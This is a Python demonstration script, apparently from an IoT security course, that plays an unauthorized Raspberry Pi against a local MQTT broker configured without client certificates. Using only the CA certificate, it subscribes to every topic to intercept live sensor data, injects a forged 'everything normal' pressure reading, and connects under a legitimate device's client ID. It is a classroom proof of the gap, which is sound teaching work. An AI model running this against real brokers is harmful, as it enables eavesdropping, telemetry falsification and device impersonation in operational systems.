"""
Rogue device demonstration - Project 5, Step 1 (Identify the Gap)

Simulates Maya's Raspberry Pi: an unauthorized device that has NOTHING except
network access and a copy of the CA certificate (certs/ca.pem), which sits in
the project folder in plain sight.

It has no client certificate and no private key of its own. Under the Project 4
configuration (require_certificate false) that is enough to:

  1. connect to the TLS broker
  2. subscribe to every topic and read live sensor data
  3. publish fake readings the dashboard will believe
  4. claim any client ID it likes, including one belonging to a real device

Run from the Project 4 "Lab Code" folder so that certs/ca.pem resolves:
    python rogue_device.py
"""

import json
import ssl
import sys
import time

import paho.mqtt.client as mqtt
from paho.mqtt.client import CallbackAPIVersion

BROKER, PORT = "localhost", 8883
CA_ONLY = "certs/ca.pem"            # the only credential this device has
WILDCARD = "grandmarina/#"
VICTIM_ID = "grandmarina-secure-pub"  # a real device's client ID

captured = []


def on_connect(client, userdata, flags, rc, properties=None):
    print(f"[ROGUE] Connected to the broker. Result code: {rc}")
    client.subscribe(WILDCARD, qos=1)
    print(f"[ROGUE] Subscribed to '{WILDCARD}' - no device certificate required.")


def on_message(client, userdata, msg):
    captured.append(msg)
    try:
        data = json.loads(msg.payload)
        detail = f"pressure={data.get('pressure_psi')} flow={data.get('flow_rate_gpm')}"
    except Exception:
        detail = msg.payload[:60]
    print(f"[ROGUE] Intercepted {msg.topic} -> {detail}")


def rogue_client(client_id):
    c = mqtt.Client(client_id=client_id, callback_api_version=CallbackAPIVersion.VERSION2)
    c.on_connect = on_connect
    c.on_message = on_message
    # Note what is NOT here: no certfile, no keyfile. Only the public CA cert.
    c.tls_set(ca_certs=CA_ONLY, cert_reqs=ssl.CERT_REQUIRED, tls_version=ssl.PROTOCOL_TLS)
    return c


print("=" * 62)
print("  ROGUE DEVICE TEST - unauthorized Raspberry Pi")
print("  Credentials held: certs/ca.pem only (no client cert, no key)")
print("=" * 62)

# --- 1 & 2: connect and eavesdrop -------------------------------------------
rogue = rogue_client("rogue-pi-in-the-closet")
try:
    rogue.connect(BROKER, PORT, 60)
except Exception as exc:
    print(f"[ROGUE] Connection refused: {exc}")
    sys.exit(1)

rogue.loop_start()
print("\n[ROGUE] Listening for 12 seconds...\n")
time.sleep(12)

# --- 3: publish a fake reading ----------------------------------------------
fake = {
    "device_id": "HYDROLOGIC-MainBuilding-001",
    "pressure_psi": 82.0,
    "flow_rate_gpm": 45.0,
    "status": "NORMAL",
    "note": "injected by an unauthorized device",
}
result = rogue.publish("grandmarina/sensors/main_building/telemetry", json.dumps(fake), qos=1)
result.wait_for_publish(5)
print(f"\n[ROGUE] Published a FAKE 'everything normal' reading. Accepted: {result.is_published()}")
time.sleep(2)
rogue.loop_stop()
rogue.disconnect()

# --- 4: impersonate a real device's client ID -------------------------------
print(f"\n[ROGUE] Reconnecting while claiming the identity '{VICTIM_ID}'...")
impostor = rogue_client(VICTIM_ID)
try:
    impostor.connect(BROKER, PORT, 60)
    impostor.loop_start()
    time.sleep(4)
    print(f"[ROGUE] Accepted as '{VICTIM_ID}'. The broker cannot tell us apart from the real device.")
    impostor.loop_stop()
    impostor.disconnect()
except Exception as exc:
    print(f"[ROGUE] Impersonation refused: {exc}")

print("\n" + "=" * 62)
print(f"  RESULT: {len(captured)} live readings intercepted, fake reading accepted,")
print("  and a legitimate device's identity successfully claimed -")
print("  all with nothing but the CA certificate.")
print("=" * 62)
